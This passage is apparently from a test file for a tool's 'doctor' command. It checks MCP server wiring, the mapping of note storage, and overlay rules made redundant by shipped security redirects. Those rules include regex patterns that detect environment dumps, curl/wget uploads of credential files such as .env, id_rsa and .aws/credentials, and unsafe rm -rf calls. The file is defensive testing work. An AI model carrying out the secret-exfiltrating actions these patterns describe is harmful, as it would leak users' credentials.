      projects: { "/home/someone": { mcpServers: { hindsight: { type: "http", url } } } },
    });
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a user-scope entry wins over a project-scope one", () => {
    const w = world(enabled, {
      mcpServers: { hindsight: { type: "http", url } },
      projects: { "/home/someone": { mcpServers: { hindsight: { type: "http", url } } } },
    });
    const r = doctor(w);
    assert.match(r.stdout, /outside keel/);
    assert.doesNotMatch(r.stdout, /only for one project/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("matched on the URL too, not just a server named 'hindsight'", () => {
    const w = world(enabled, { mcpServers: { brain: { type: "http", url } } });
    const r = doctor(w);
    assert.match(r.stdout, /wired as an MCP server/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("an unreadable ~/.claude.json is not a failure", () => {
    const w = world(enabled);
    writeFileSync(join(w.root, ".claude.json"), "{ not json");
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /not configured/);
    rmSync(w.root, { recursive: true, force: true });
  });
});

/**
 * The mapping check: doctor asks Basic Memory where notes actually land.
 * Field incident, 2026-07-30: both of the adapter's projects pointed into a
 * session tmpdir while doctor said "all good" — the env var's directory
 * existed, and nothing checked that the adapter had a project there. A reboot
 * would have taken the notes with it.
 */
describe("doctor checks the adapter's project mapping, not just the directory", () => {
  const enabled = JSON.stringify([{ id: "keel-memory@keel", enabled: true }]);

  function uvxSays(w, body) {
    writeFileSync(
      join(w.bin, "uvx"),
      `#!/bin/sh\nif [ "$1 $2 $3" = "basic-memory project list" ]; then printf '%s' '${body.replace(/'/g, "'\\''")}'; exit 0; fi\nexit 0\n`,
    );
    chmodSync(join(w.bin, "uvx"), 0o755);
  }

  test("a project at the notes home (stated via ~) -> all good", () => {
    const w = world(enabled);
    uvxSays(w, JSON.stringify({ projects: [{ name: "main", local_path: "~/notes" }] }));
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("projects exist but none at the notes home -> problem, with the move fix", () => {
    const w = world(enabled);
    uvxSays(w, JSON.stringify({ projects: [{ name: "main", local_path: "/tmp/somewhere-else" }] }));
    const r = doctor(w);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /notes are landing at/);
    assert.match(r.stdout, /basic-memory project add keel/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("no projects at all -> problem, with the add fix", () => {
    const w = world(enabled);
    uvxSays(w, JSON.stringify({ projects: [] }));
    const r = doctor(w);
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /no projects registered/);
    rmSync(w.root, { recursive: true, force: true });
  });

  test("a CLI that answers garbage fails open — a skipped check is not a problem", () => {
    const w = world(enabled);
    uvxSays(w, "not json at all");
    const r = doctor(w);
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /all good/);
    rmSync(w.root, { recursive: true, force: true });
  });
});

/**
 * #41: after `keel update` ships a redirect, an overlay rule that copied it by
 * hand is a corpse. Overlay blocks run before the shipped redirects, and some
 * copies are coarser than the shipped pattern, so they keep catching commands
 * the shipped rule lets through. Doctor names each by its reason and removes
 * them on a yes, with a dated backup and the undo.
 *
 * "Duplicates" is judged against policy/redirect-examples.json: a rule that
 * catches every command listed for one shipped redirect.
 */
describe("doctor flags overlay rules a shipped redirect makes redundant", () => {
  const POLICY = join(HERE, "..", "policy", "security.json");
  const EXAMPLES = join(HERE, "..", "policy", "redirect-examples.json");
  const GUARD = join(HERE, "..", "hooks", "security-guard.mjs");
  const ok = JSON.stringify([{ id: "keel-memory@keel", enabled: true }]);

  // The owner's four 2026-11-14 overlay blocks, patterns as written then.
  const NOVEMBER = [
    {
      pattern: String.raw`\b(?:printenv|env)\s*(?:\||>|$)`,
      reason: "Looks like an environment dump: the word env or printenv sits right before |, > or the end of the command. Never dump the environment.",
    },
    {
      pattern: String.raw`\b(?:curl|wget)\b[^\n]*(?:-d|--data|--data-binary|-T|--upload-file|-F|--form)[^\n]*(?:\.env|id_rsa|id_ed25519|\.aws/credentials|\.ssh/|secret|token|password|\.pem)`,
      reason: "Looks like sending a secret over HTTP: curl or wget with -d/-T/-F on the same line as a secret-sounding word.",
    },
    {
      pattern: String.raw`\b(?:curl|wget)\b[^\n]*(?:-T\s|--upload-file\s|--data-binary\s+@|--data\s+@|--data-raw\s+@|-d\s+@|-F\s+[^\n]*@)`,
      reason: "Looks like uploading a local file over HTTP. Send the body inline.",
    },
    {
      pattern: String.raw`(?:^|[\n;&|(]|\b(?:do|then|else|xargs|sudo|exec)\s)\s*rm\s+(?:-[A-Za-z]+\s+)*-[A-Za-z]*[rRf][A-Za-z]*\b[^\n;&|]*\$(?:[A-Za-z_]|\{[A-Za-z_]\w*\})`,
      reason: "rm -r/-f on a path built from a variable that could be empty. Guard each variable.",
    },
  ];
  const UNRELATED_BLOCK = { pattern: String.raw`\bterraform\s+destroy\b`, reason: "Never destroy infrastructure from a session." };
  const UNRELATED_REDIRECT = { pattern: String.raw`\bnpm\s+publish\b`, reason: "Publish from CI: push a tag instead." };

  function withOverlay(overlay, args = []) {
    const w = world(ok);
    const file = join(w.root, "policy.json");
    const text = overlay === null ? null : typeof overlay === "string" ? overlay : JSON.stringify(overlay, null, 2) + "\n";
    if (text !== null) writeFileSync(file, text);
    const r = doctor(w, { KEEL_POLICY_FILE: file }, args);
    const after = text === null ? null : readFileSync(file, "utf-8");
    const backups = readdirSync(w.root).filter((n) => n.startsWith("policy.json.keel-backup"));
    const read = (n) => readFileSync(join(w.root, n), "utf-8");
    return { ...r, text, after, backups, read, root: w.root, file, done: () => rmSync(w.root, { recursive: true, force: true }) };
  }

  test("every representative command is redirected by the shipped rule it stands for", () => {
    const shipped = JSON.parse(readFileSync(POLICY, "utf-8")).bash.redirect;
    const { examples } = JSON.parse(readFileSync(EXAMPLES, "utf-8"));
    for (const rule of shipped) {
      const owners = examples.filter((e) => rule.reason.startsWith(e.reason));
      assert.equal(owners.length, 1, `shipped redirect has ${owners.length} example lists: ${rule.reason.slice(0, 60)}`);
    }
    assert.equal(examples.length, shipped.length, "an example list names no shipped redirect");
    const act = mkdtempSync(join(tmpdir(), "keel-doc-ex-"));
    for (const e of examples) {
      assert.ok(e.commands.length > 0, e.reason);
      for (const command of e.commands) {
        const r = spawnSync(process.execPath, [GUARD], {
          input: JSON.stringify({ tool_name: "Bash", tool_input: { command } }),
          encoding: "utf-8",
          env: { ...process.env, KEEL_ACTIVITY_DIR: act },
        });
        assert.equal(r.status, 2, `${command}: ${r.stdout}${r.stderr}`);
        assert.ok(r.stderr.startsWith(`[keel] REDIRECTED: ${e.reason}`), `${command} -> ${r.stderr.split("\n")[0]}`);
      }
      // The rewrites and passes doctor tests a flagged rule against must
      // really pass the guard, or "which the shipped rule lets through" lies.
      assert.ok(e.passes?.length > 0, `no passes listed: ${e.reason}`);
      for (const command of e.passes) {
        const r = spawnSync(process.execPath, [GUARD], {
          input: JSON.stringify({ tool_name: "Bash", tool_input: { command } }),
          encoding: "utf-8",
          env: { ...process.env, KEEL_ACTIVITY_DIR: act, KEEL_POLICY_FILE: "/nonexistent/keel/policy.json" },
        });
        assert.equal(r.status, 0, `should pass: ${command}: ${r.stderr}`);
        assert.equal(JSON.parse(r.stdout).continue, true, `should pass: ${command}: ${r.stdout}`);
      }
    }
    rmSync(act, { recursive: true, force: true });
  });

  test("a flagged rule broader than the shipped one names what removing it loosens", () => {
    const r = withOverlay({ bash: { blocked: NOVEMBER } });
    // November's env rule catches env as a word before |, which the shipped
    // rules let through inside a grep pattern.
    assert.match(r.stdout, /also catches `grep -E "env\|hook" src`, which the shipped rule lets through/);
    // November's exfil rule reads -to in a URL slug as -T.
    assert.match(r.stdout, /also catches `curl -s https:\/\/example\.com\/posts\/how-to-rotate-a-token -o p\.html`/);
    r.done();
  });

  test("an exact copy of the shipped pattern names nothing it loosens", () => {
    const shipped = JSON.parse(readFileSync(POLICY, "utf-8")).bash.redirect;
    const rm = shipped.find((s) => s.reason.startsWith("rm -r/-f on a path"));
    const r = withOverlay({ bash: { blocked: [{ pattern: rm.pattern, reason: "my copy of the rm rule" }] } });
    assert.match(r.stdout, /1 rule\(s\) in your policy overlay/);
    assert.doesNotMatch(r.stdout, /also catches/);
    r.done();
  });

  test("the four November rules are flagged, rule by rule, and nothing is written", () => {
    const r = withOverlay({ bash: { blocked: NOVEMBER } });
    assert.equal(r.status, 0, r.stdout);
    assert.match(r.stdout, /4 rule\(s\) in your policy overlay duplicate a shipped redirect/);
    for (const rule of NOVEMBER) assert.ok(r.stdout.includes(rule.reason.split(/[.:]/)[0]), `not named: ${rule.reason}`);
    assert.match(r.stdout, /covered by: Looks like an environment dump/);
    assert.match(r.stdout, /covered by: Possible credential exfiltration over HTTP/);
    assert.match(r.stdout, /covered by: Uploading a local file over HTTP/);
    assert.match(r.stdout, /covered by: rm -r\/-f on a path built from a variable/);
    assert.match(r.stdout, /fix: keel doctor --clean-overlay yes/);
    assert.equal(r.after, r.text);
    assert.deepEqual(r.backups, []);
    r.done();
  });

  test("a copy kept under bash.redirect is flagged too", () => {
    const r = withOverlay({ bash: { redirect: [NOVEMBER[3]] } });
    assert.match(r.stdout, /1 rule\(s\) in your policy overlay/);
    assert.match(r.stdout, /bash\.redirect/);
    r.done();
  });

  test("no overlay, a clean one, and one with only unrelated rules are not flagged", () => {
    for (const overlay of [
      null,
      { github: { owners: ["someone"] } },
      { bash: { blocked: [UNRELATED_BLOCK], redirect: [UNRELATED_REDIRECT], confirm: [NOVEMBER[0]] } },
    ]) {
      const r = withOverlay(overlay);
      assert.equal(r.status, 0, r.stdout);
      assert.doesNotMatch(r.stdout, /duplicate a shipped redirect/);
      assert.doesNotMatch(r.stdout, /--clean-overlay/);
      if (overlay) assert.match(r.stdout, /✔.* policy overlay: no rule duplicates a shipped redirect/);
      assert.equal(r.after, r.text);
      r.done();
    }
  });

  test("accepting writes a dated backup, leaves valid JSON without them, keeps the rest, and prints the undo", () => {
    const overlay = {
      _comment: ["mine"],
      bash: { blocked: [UNRELATED_BLOCK, ...NOVEMBER], redirect: [UNRELATED_REDIRECT], allow: [{ pattern: "^ls$" }] },
      github: { owners: ["someone"] },
    };
    const r = withOverlay(overlay, ["--clean-overlay", "yes"]);
    assert.equal(r.status, 0, r.stdout);
    assert.equal(r.backups.length, 1, r.stdout);
    assert.match(r.backups[0], /^policy\.json\.keel-backup-\d{8}-\d{6}$/);
    assert.equal(r.read(r.backups[0]), r.text);
    const now = JSON.parse(r.after);
    assert.deepEqual(now, { ...overlay, bash: { ...overlay.bash, blocked: [UNRELATED_BLOCK] } });
    assert.match(r.stdout, /removed 4 rule\(s\)/);
    const undo = r.stdout.split("\n").find((l) => /undo:/.test(l));
    assert.ok(undo?.includes(`cp '${join(r.root, r.backups[0])}' '${r.file}'`), r.stdout);
    r.done();
  });

  test("an emptied section is dropped, not left as []", () => {
    const r = withOverlay({ bash: { blocked: NOVEMBER } }, ["--clean-overlay", "yes"]);
    assert.deepEqual(JSON.parse(r.after), { bash: {} });
    r.done();
  });

  test("declining, or a run without a terminal, changes nothing", () => {
    for (const args of [["--clean-overlay", "no"], []]) {
      const r = withOverlay({ bash: { blocked: NOVEMBER } }, args);
      assert.equal(r.after, r.text);
      assert.deepEqual(r.backups, []);
      if (args.length) assert.match(r.stdout, /not removed — declined/);
      r.done();
    }
  });

  /**
   * The overlay path is computed twice: USER_POLICY in the guard and
   * policyOverlayPath() in bin/keel. A shared module would be one source, but
   * a static import is a new way for the guard to crash before it can fail
   * closed (a crashed hook is non-blocking), and tests copy the guard alone.
   * So the two are pinned to agree: for each way the path is chosen, the file
   * the guard names in a redirect is the one doctor reads.
   */
  test("the guard and doctor agree on the overlay path", () => {
    const cases = [
      ["the default under HOME", (root) => ({})],
      ["XDG_CONFIG_HOME", (root) => ({ XDG_CONFIG_HOME: join(root, "xdg") })],
      ["KEEL_POLICY_FILE", (root) => ({ KEEL_POLICY_FILE: join(root, "elsewhere", "p.json"), XDG_CONFIG_HOME: join(root, "xdg") })],
    ];
    for (const [name, make] of cases) {
      const w = world(ok);
      const env = { ...process.env, HOME: w.root, CLAUDE_CONFIG_DIR: w.cfg, ...make(w.root) };
      for (const k of ["KEEL_POLICY_FILE", "XDG_CONFIG_HOME"]) if (!(k in make(w.root))) delete env[k];
      const g = spawnSync(process.execPath, [GUARD], {
        input: JSON.stringify({ tool_name: "Bash", tool_input: { command: "git config --list" } }),
        encoding: "utf-8",
        env: { ...env, KEEL_ACTIVITY_DIR: join(w.root, "act") },
      });
      const path = /exempt it in (\S+):\n/.exec(g.stderr)?.[1];
      assert.ok(path?.startsWith(w.root), `${name}: guard named ${path}\n${g.stderr}`);
      mkdirSync(dirname(path), { recursive: true });
      writeFileSync(path, "{}\n");
      const d = spawnSync(process.execPath, [KEEL, "doctor"], { encoding: "utf-8", env: { ...env, PATH: `${w.bin}:${process.env.PATH}` } });
      assert.ok(d.stdout.includes(path.replace(w.root, "~")), `${name}: doctor did not read ${path}\n${d.stdout}`);
      rmSync(w.root, { recursive: true, force: true });
    }
  });

  test("keel help names the check and its switch", () => {
    const r = spawnSync(process.execPath, [KEEL, "help"], { encoding: "utf-8" });
    const block = r.stdout.slice(r.stdout.indexOf("keel doctor"), r.stdout.indexOf("keel update"));
    assert.match(block, /--clean-overlay yes\|no/);
    assert.match(block, /overlay rules a shipped redirect makes redundant/);
    assert.match(block, /dated backup/);
  });

  test("an overlay that isn't valid JSON is a problem: the guard fails closed on it", () => {
    const r = withOverlay("{ not json");
    assert.equal(r.status, 1, r.stdout);
    assert.match(r.stdout, /policy overlay is not valid JSON/);
    assert.equal(r.after, r.text);
    r.done();
  });
});
